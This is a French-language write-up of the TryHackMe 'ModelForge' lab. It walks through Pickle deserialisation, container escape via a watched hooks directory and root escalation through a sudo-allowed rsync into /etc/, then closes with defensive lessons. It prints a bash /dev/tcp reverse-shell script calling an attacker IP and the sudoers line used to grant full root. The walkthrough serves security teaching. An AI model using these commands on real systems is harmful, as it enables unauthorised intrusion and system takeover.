# TryHackMe – ModelForge <https://tryhackme.com/room/dotwutsmodelforge>

## Write-up complet – De l'exploitation Pickle à root

### 1. Objectif du laboratoire

La room ModelForge illustre plusieurs mécanismes de compromission :

1. Exploitation d'une désérialisation Python non sécurisée (Pickle).
2. Obtention d'un shell dans un conteneur applicatif.
3. Exploitation d'un répertoire partagé avec l'hôte.
4. Évasion du conteneur via un mécanisme de validation externe.
5. Élévation de privilèges avec une mauvaise configuration de `rsync` dans sudoers.

### 2. Première étape : exploitation Pickle

**Objectif : obtenir un shell sous l'utilisateur `app`.**

L'application ModelForge accepte le chargement de modèles. Le scénario exploite le traitement d'un fichier Pickle malveillant.

En Python, la méthode spéciale `__reduce__()` peut définir le comportement d'un objet lors de sa désérialisation.

Un objet Pickle construit de manière malveillante peut ainsi provoquer l'exécution d'une commande lors de son chargement.

Le payload utilisé établissait une connexion TCP inversée vers Kali :

- Adresse Kali : `192.168.132.212`
- Port : `4445`
- Cible : instance ModelForge de TryHackMe.

### Gestion du shell avec Penelope

Sur Kali :

``` sh
penelope -i tun0 -p 4445
```

Penelope reçoit la connexion et améliore automatiquement le terminal :

``` sh
[+] [New Reverse Shell]
[+] Attempting to deploy Python Agent...
[+] PTY upgrade successful
```

L'intérêt de Penelope est de fournir un shell interactif avec gestion du pseudo-terminal (PTY), sans devoir effectuer manuellement les manipulations délicates avec `Ctrl+Z`, `stty raw -echo` et `fg`.

Vérification :

``` sh
whoami
id
tty
echo $TERM
```

Résultat :

``` sh
app
uid=1500(app) gid=1500(app)
 /dev/pts/1
xterm-256color
```

**Flag 1 :**

```
THM{p1ckl3_XXXXXX}
```

### 3. Deuxième étape : découverte du mécanisme de hooks

**Objectif : comprendre comment sortir du conteneur.**

Dans le conteneur, inspection du répertoire applicatif :

```sh
ls -la /srv/app
```

Puis :

```sh
cat /srv/app/registry/notes.txt
```

Les notes indiquent que la validation des modèles a été déplacée hors du conteneur API.

Un worker externe, exécuté sur l'hôte, surveille un répertoire partagé :

```sh
/srv/app/registry/hooks
```

Ce répertoire est accessible en écriture à l'utilisateur `app`.

Vérification :

```sh
ls -al /srv/app/registry/hooks
```

La faiblesse réside dans la confiance accordée aux scripts déposés dans ce répertoire partagé.

### 4. Dépôt du script rev.sh

Création du script dans le répertoire surveillé :

```sh
nano /srv/app/registry/hooks/rev.sh
```

Contenu :

```sh
#!/bin/bash
/bin/bash -i >& /dev/tcp/192.168.132.212/4445 0>&1
```

Explications :

- `#!/bin/bash` : indique l'interpréteur.
- `/bin/bash -i` : lance un shell interactif.
- `/dev/tcp/192.168.132.212/4445` : établit une connexion TCP vers Kali.
- `>&` et `0>&1` : redirigent les flux d'entrée et de sortie.

Ajout des droits d'exécution :

```sh
chmod 755 /srv/app/registry/hooks/rev.sh
```

Vérification :

```sh
cat /srv/app/registry/hooks/rev.sh
```

Le worker externe détecte le script et l'exécute. Une nouvelle connexion arrive dans Penelope.

### 5. Troisième étape : accès à l'hôte

La nouvelle session correspond à l'utilisateur :

```sh
modelsvc
```

Le nom de la machine est :

```sh
modelforge
```

Cette fois, nous ne sommes plus dans le conteneur applicatif.

Vérification :

```sh
whoami
hostname
```

Accès au deuxième flag :

```sh
cat /home/modelsvc/flag2.txt
```

**Flag 2 :**

``` sh
THM{h0st_XXXXXXXXX}
```

### 6. Quatrième étape : découverte de la mauvaise configuration sudo

**Objectif : identifier les commandes exécutables avec les privilèges root.**

Sous `modelsvc` :

``` sh
sudo -l
```

Résultat :

```sh
User modelsvc may run the following commands on modelforge:

(root) NOPASSWD: /usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/ /etc/
```

Interprétation :

- `(root)` : la commande est exécutée avec les privilèges root.
- `NOPASSWD` : aucun mot de passe n'est demandé.
- `/usr/bin/rsync` : outil de synchronisation de fichiers.
- Le répertoire source est `/opt/modelforge/shared-registry/etc/`.
- La destination est `/etc/`.

Le problème est que l'utilisateur `modelsvc` peut écrire dans le répertoire source.

Il peut donc préparer des fichiers qui seront ensuite copiés dans `/etc/` par une commande exécutée en tant que root.

### 7. Cinquième étape : exploitation de rsync et sudoers

Inspection du répertoire partagé :

```sh
ls /opt/modelforge/shared-registry
```

Résultat :

```sh
hooks
notes.txt
```

On constate que le répertoire `etc` n'existe pas encore.

Création de l'arborescence :

```sh
mkdir -p /opt/modelforge/shared-registry/etc/sudoers.d
```

Création d'un fichier de configuration sudoers :

```sh
nano /opt/modelforge/shared-registry/etc/sudoers.d/modelsvc
```

Contenu attendu pour accorder tous les privilèges sudo à modelsvc :

```sh
modelsvc ALL=(ALL) NOPASSWD: ALL
```

Explication :

- `modelsvc` : utilisateur concerné.
- `ALL` : toutes les machines.
- `(ALL)` : possibilité d'exécuter les commandes en tant que n'importe quel utilisateur, notamment root.
- `NOPASSWD: ALL` : aucune authentification supplémentaire n'est demandée.

Le fichier est placé dans `sudoers.d`, un répertoire destiné aux configurations sudo complémentaires.

### Déclenchement de la synchronisation

La commande autorisée par sudo est exécutée :

```sh
sudo /usr/bin/rsync -rlptD /opt/modelforge/shared-registry/etc/ /etc/
```

Elle copie l'arborescence source vers `/etc/`.

Le fichier :

```sh
/opt/modelforge/shared-registry/etc/sudoers.d/modelsvc
```

est ainsi copié vers :

```sh
/etc/sudoers.d/modelsvc
```

Comme la synchronisation est exécutée avec les privilèges root, le fichier est installé dans le répertoire système avec le propriétaire root.

L'option `-p` conserve les permissions du fichier source. Le fichier ne doit pas être modifiable par le groupe ou les autres utilisateurs pour être accepté par sudo.

#### Vérification de l'élévation

```sh
sudo -l
```

Nouveau résultat :

```sh
User modelsvc may run the following commands on modelforge:

(ALL) NOPASSWD: ALL
```

La configuration sudo a bien été modifiée.

### 8. Sixième étape : accès root

Exécution :

```sh
sudo su
```

Vérification :

```sh
whoami
```

Résultat :

```sh
root
```

Accès au répertoire root :

```sh
cd /root
ls
```

Récupération du troisième flag :

```sh
cat /root/flag3.txt
```

#### Flag 3

```sh
THM{rsync_XXXXXXXX}
```

### 9. Synthèse de la chaîne d'exploitation

| Étape | Vulnérabilité ou faiblesse              | Résultat                    |
| ----- | --------------------------------------- | --------------------------- |
| 1     | Désérialisation Pickle dangereuse       | Shell `app`                 |
| 2     | Répertoire hooks accessible en écriture | Dépôt de `rev.sh`           |
| 3     | Worker externe de validation            | Shell `modelsvc` sur l'hôte |
| 4     | Commande rsync autorisée par sudo       | Synchronisation privilégiée |
| 5     | Mauvaise gestion du répertoire sudoers  | Droits sudo complets        |
| 6     | `sudo su`                               | Accès root                  |

### 10. Enseignements de sécurité

#### Pickle

Ne jamais désérialiser des données Pickle provenant d'une source non fiable. Privilégier des formats de données qui ne permettent pas l'exécution de code lors de leur lecture.

#### Répertoires partagés et hooks

Un répertoire partagé entre un conteneur et l'hôte doit être considéré comme une frontière de sécurité. Il ne faut jamais exécuter aveuglément des scripts déposés par un utilisateur non privilégié.

##### Isolation des conteneurs

L'isolation d'un conteneur ne protège pas l'hôte si des mécanismes externes lui font confiance et exécutent ses fichiers avec des privilèges supérieurs.

#### Sudo et rsync

Une commande autorisée par sudo doit être évaluée dans son ensemble : exécutable, arguments, répertoires source et destination, permissions et liens symboliques.

Autoriser un utilisateur à synchroniser un répertoire qu'il contrôle vers `/etc/` constitue une configuration particulièrement dangereuse.

#### Principe général

La compromission ne repose pas sur une seule vulnérabilité, mais sur l'enchaînement de plusieurs mauvaises configurations :

désérialisation dangereuse → exécution de code → répertoire partagé → worker privilégié → mauvaise configuration sudo → root.

### **Point important à retenir**

La partie la plus intéressante de cette room est l'enchaînement entre les trois contextes :

Étape 1

### Conteneur applicatif

`app` — UID 1500

Exploitation Pickle

Étape 2

#### Hôte Linux

`modelsvc`

Exploitation du worker et des hooks

Étape 3

#### Hôte Linux – privilèges root

`root`

Abus de la synchronisation rsync vers `/etc/`


